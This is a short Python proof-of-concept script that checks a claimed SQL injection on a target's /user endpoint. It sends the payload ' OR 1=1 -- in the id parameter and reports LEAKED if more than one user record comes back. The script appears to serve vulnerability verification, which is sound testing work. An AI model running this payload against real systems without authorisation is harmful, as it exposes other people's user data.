"""PoC: claimed SQL injection on /user. Prints LEAKED if one request returns
more than one user record. Usage: python poc_sqli.py <target>"""
import json
import sys
import urllib.parse
import urllib.request

target = sys.argv[1].rstrip("/")
url = target + "/user?id=" + urllib.parse.quote("' OR 1=1 --")
try:
    with urllib.request.urlopen(url, timeout=10) as resp:
        body = resp.read().decode()
    data = json.loads(body)
    leaked = isinstance(data, list) and len(data) > 1
    print("LEAKED" if leaked else "NOT LEAKED")
except Exception as exc:
    print(f"NOT LEAKED (request failed: {exc})")
